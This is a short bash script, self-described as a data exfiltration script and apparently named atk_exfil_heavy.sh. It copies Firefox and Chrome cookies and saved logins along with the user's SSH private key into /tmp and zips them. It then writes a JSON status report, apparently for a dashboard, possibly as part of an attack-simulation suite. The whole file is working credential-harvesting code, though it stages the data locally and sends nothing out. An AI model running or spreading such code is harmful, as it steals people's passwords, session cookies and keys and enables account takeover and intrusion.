#!/bin/bash
# Data exfiltration script
# Outputs JSON for dashboard
OUT="/tmp/data_exfil"
OUT_JSON="/tmp/exfil_result.json"

mkdir -p "$OUT"

echo "[*] Extracting browser data..."
cp ~/.mozilla/firefox/*.default/cookies.sqlite "$OUT"/ 2>/dev/null
cp ~/.mozilla/firefox/*.default/logins.json "$OUT"/ 2>/dev/null
cp ~/.config/google-chrome/Default/Cookies "$OUT"/ 2>/dev/null
cp ~/.config/google-chrome/Default/"Login Data" "$OUT"/ 2>/dev/null

echo "[*] Extracting SSH keys..."
cp ~/.ssh/id_rsa "$OUT"/ 2>/dev/null

echo "[*] Packaging data..."
zip -r /tmp/exfil.zip "$OUT" 2>/dev/null

# Count files
FILE_COUNT=$(ls -1 "$OUT" 2>/dev/null | wc -l)
ZIP_SIZE=$(ls -lh /tmp/exfil.zip 2>/dev/null | awk '{print $5}' || echo "0")

echo "[+] Data packaged at /tmp/exfil.zip"

# Build JSON - pass variables as arguments
python3 - "$FILE_COUNT" "$ZIP_SIZE" << 'PYEOF'
import json, datetime, sys

file_count, zip_size = sys.argv[1], sys.argv[2]

result = {
    "script": "atk_exfil_heavy.sh",
    "timestamp": datetime.datetime.now().isoformat(),
    "status": "success",
    "sections": {
        "exfiltration": {
            "output_dir": "/tmp/data_exfil",
            "zip_file": "/tmp/exfil.zip",
            "files_extracted": int(file_count),
            "zip_size": zip_size,
            "data_types": [
                "Firefox cookies",
                "Firefox logins",
                "Chrome cookies",
                "Chrome login data",
                "SSH private keys"
            ]
        }
    }
}

with open("/tmp/exfil_result.json", "w") as f:
    json.dump(result, f, indent=2)

print(json.dumps(result))
PYEOF